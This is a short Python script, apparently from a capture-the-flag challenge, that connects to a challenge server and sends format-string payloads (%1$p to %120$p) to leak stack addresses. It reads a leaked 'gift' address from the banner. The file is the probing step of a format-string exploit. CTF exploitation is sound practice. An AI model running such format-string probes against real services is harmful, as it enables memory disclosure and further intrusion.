#!/usr/bin/env python3
import socket
import re
import sys
import time

HOST = "challs.scriptsorcerers.xyz"
PORT = 10031

def recv_until(sock, token=b"Enter input: ", timeout=3):
    sock.settimeout(timeout)
    data = b""
    while token not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data

def one(payload: bytes):
    s = socket.create_connection((HOST, PORT), timeout=5)
    banner = recv_until(s)

    m = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    gift = m.group(1).decode() if m else "?"

    s.sendall(payload + b"\n")
    out = recv_until(s)
    s.close()

    # strip next prompt
    out = out.replace(b"Enter input: ", b"")
    return gift, out.strip()

print("[+] probing stack offsets with %<i>$p")
for i in range(1, 121):
    payload = f"%{i}$p".encode()
    try:
        gift, out = one(payload)
        print(f"{i:03d}: gift={gift} leak={out.decode(errors='replace')}")
    except Exception as e:
        print(f"{i:03d}: ERR {e}")